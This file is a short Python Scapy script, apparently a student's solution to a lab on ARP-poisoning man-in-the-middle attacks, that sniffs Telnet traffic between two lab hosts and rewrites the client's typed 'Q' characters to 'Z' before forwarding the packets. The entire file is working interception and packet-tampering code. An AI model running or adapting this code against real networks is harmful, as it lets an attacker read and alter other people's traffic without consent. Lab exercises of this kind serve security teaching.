#!/usr/bin/python3

# sysctl net.ipv4.ip_forward = 0

from scapy.all import *

# STEP2: without IP forward Ping request will send but no reply back.
# after that will arp to know real address and PING continue with real hosts.
# STEP3: With IP forwarding, Ping will send to Attacker then attacker forward
# STEP4: Launch MITM Attack
# A: Telnet Client
# B: Telnet Server
# Task: Replace each typed character with a Q with Z
# Set no ip forward: sysctl net.ipv4.ip_forward=0
IP_A = "10.9.0.5"
MAC_A = "02:42:0a:09:00:05"
IP_B = "10.9.0.6"
MAC_B = "02:42:0a:09:00:06"


def spoof_pkt(pkt):
    ls(pkt)
    if pkt[IP].src == IP_A and pkt[IP].dst == IP_B:
        # Create a new packet based on the captured one.
        # 1) We need to delete the checksum in the IP & TCP headers,
        #    because our modification will make them invalid.
        #    Scapy will recalculate them if these fields are missing.
        # 2) We also delete the original TCP payload.
        newpkt = IP(bytes(pkt[IP]))
        del newpkt.chksum
        del newpkt[TCP].payload
        del newpkt[TCP].chksum

        ################################################################
        # Construct the new payload based on the old payload.
        # Students need to implement this part.

        if pkt[TCP].payload:
            data = pkt[TCP].payload.load  # The original payload data
            newdata = data.replace(b"Q", b"Z")
            send(newpkt / newdata)
        else:
            send(newpkt)
    ################################################################
    elif pkt[IP].src == IP_B and pkt[IP].dst == IP_A:
        # Create new packet based on the captured one
        # Do not make any change
        newpkt = IP(bytes(pkt[IP]))
        del newpkt.chksum
        del newpkt[TCP].chksum
        send(newpkt)


f = f"tcp and (ether src {MAC_A} or ether src {MAC_B})"
pkt = sniff(iface="eth0", filter=f, prn=spoof_pkt)
